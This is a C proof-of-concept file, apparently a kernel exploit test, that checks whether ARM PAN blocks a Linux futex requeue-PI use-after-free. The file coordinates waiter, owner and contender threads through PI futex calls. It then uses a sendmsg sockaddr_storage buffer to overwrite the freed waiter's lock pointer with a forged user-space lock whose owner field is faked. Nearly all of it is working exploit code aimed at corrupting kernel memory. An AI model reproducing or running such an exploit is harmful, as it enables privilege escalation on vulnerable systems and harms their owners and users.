/* uaf9_test.c — 用 sendmsg 的 sockaddr_storage 覆写 W->lock，检验 PAN 是否拦截 */
#define _GNU_SOURCE
#include <stdio.h>
#include <string.h>
#include <unistd.h>
#include <errno.h>
#include <stdint.h>
#include <pthread.h>
#include <sys/mman.h>
#include <sys/syscall.h>
#include <sys/socket.h>
#include <sys/un.h>
#include <sys/uio.h>
#include <linux/futex.h>
#include <time.h>

static volatile uint32_t *f_target,*f_wait,*f_chain,*f_hold;
static volatile int waiter_ready, owner_started, waiter_waiting, phase;
static int sv[2];
static void *fake_lock;
#define FAKE_OWNER 0x1000UL

static long fop(volatile uint32_t *u,int op,uint32_t val,void*to,void*u2,uint32_t v3){
  return syscall(SYS_futex,u,op,val,to,u2,v3);
}

static void *waiter_thread(void *x){
  (void)x;
  fop(f_chain,FUTEX_LOCK_PI,0,NULL,NULL,0);
  waiter_ready=1;
  while(!owner_started) usleep(1000);
  struct timespec ts; clock_gettime(CLOCK_MONOTONIC,&ts); ts.tv_sec+=1;
  waiter_waiting=1;
  long w=fop(f_wait,FUTEX_WAIT_REQUEUE_PI,0,&ts,(void*)f_target,0);
  printf("waiter wait ret=%ld errno=%d tid=%d W_phase\n",w,errno,gettid());
  /* 成为 f_hold owner */
  long lh=fop(f_hold,FUTEX_LOCK_PI,0,NULL,NULL,0);
  printf("waiter holds f_hold ret=%ld errno=%d\n",lh,errno);
  while(phase<1) usleep(1000);
  /* 用 sendmsg 的 sockaddr_storage 覆盖栈槽：W+0x30..W+0x40 */
  struct sockaddr_un sa; memset(&sa,0,sizeof sa);
  sa.sun_family=AF_UNIX;
  uint64_t *q=(uint64_t*)(void*)sa.sun_path;   /* sun_path 起始 = 栈缓冲 +0x02 */
  /* sockaddr 在栈上偏移 0x3d58，sun_path 在 +0x02 → q[0] 在 0x3d5a，不对齐；
     为对齐我们用整块 sockaddr：offset 0x10 相对 sockaddr 起点 */
  unsigned char *raw=(unsigned char*)&sa;
  *(uint64_t*)(raw+0x08) = 0x0UL;                 /* waiter->task (W+0x30) */
  *(uint64_t*)(raw+0x10) = (uint64_t)(uintptr_t)fake_lock; /* waiter->lock (W+0x38) */
  struct iovec iov; char b[8]="x"; iov.iov_base=b; iov.iov_len=1;
  struct msghdr m; memset(&m,0,sizeof m);
  m.msg_name=&sa; m.msg_namelen=sizeof sa;
  m.msg_iov=&iov; m.msg_iovlen=1;
  sendmsg(sv[0],&m,MSG_DONTWAIT);
  printf("waiter sendmsg done fake_lock=%p\n", fake_lock);
  while(phase<2) usleep(1000);
  sleep(3);
  printf("waiter done\n");
  return NULL;
}

static void *owner_thread(void *x){
  (void)x;
  fop(f_target,FUTEX_LOCK_PI,0,NULL,NULL,0);
  while(!waiter_ready) usleep(1000);
  owner_started=1;
  long lch=fop(f_chain,FUTEX_LOCK_PI,0,NULL,NULL,0);
  printf("owner lock chain ret=%ld\n",lch);
  return NULL;
}

static void *contender(void *x){
  (void)x;
  printf("contender locking f_hold...\n"); fflush(stdout);
  long l=fop(f_hold,FUTEX_LOCK_PI,0,NULL,NULL,0);
  printf("contender ret=%ld errno=%d\n",l,errno);
  return NULL;
}

int main(void){
  if(socketpair(AF_UNIX,SOCK_DGRAM,0,sv)) return 1;
  fake_lock=mmap(NULL,4096,PROT_READ|PROT_WRITE,MAP_PRIVATE|MAP_ANONYMOUS,-1,0);
  *(uint64_t*)((char*)fake_lock+0x18)=FAKE_OWNER;   /* fake lock->owner */
  printf("fake_lock=%p owner_at+0x18=0x%lx\n", fake_lock, (unsigned long)FAKE_OWNER);
  f_target=mmap(NULL,4096,PROT_READ|PROT_WRITE,MAP_SHARED|MAP_ANONYMOUS,-1,0);
  f_wait  =mmap(NULL,4096,PROT_READ|PROT_WRITE,MAP_SHARED|MAP_ANONYMOUS,-1,0);
  f_chain =mmap(NULL,4096,PROT_READ|PROT_WRITE,MAP_SHARED|MAP_ANONYMOUS,-1,0);
  f_hold  =mmap(NULL,4096,PROT_READ|PROT_WRITE,MAP_SHARED|MAP_ANONYMOUS,-1,0);
  *f_target=0;*f_wait=0;*f_chain=0;*f_hold=0;
  pthread_t tw,to,tc;
  pthread_create(&tw,NULL,waiter_thread,NULL);
  pthread_create(&to,NULL,owner_thread,NULL);
  while(!waiter_waiting||!owner_started) usleep(1000);
  usleep(100000);
  long r=fop(f_wait,FUTEX_CMP_REQUEUE_PI,1,(void*)1,(void*)f_target,0);
  printf("REQUEUE ret=%ld errno=%d\n",r,errno);
  sleep(2); phase=1; sleep(2);
  pthread_create(&tc,NULL,contender,NULL);
  sleep(3);
  printf("done\n");
  return 0;
}
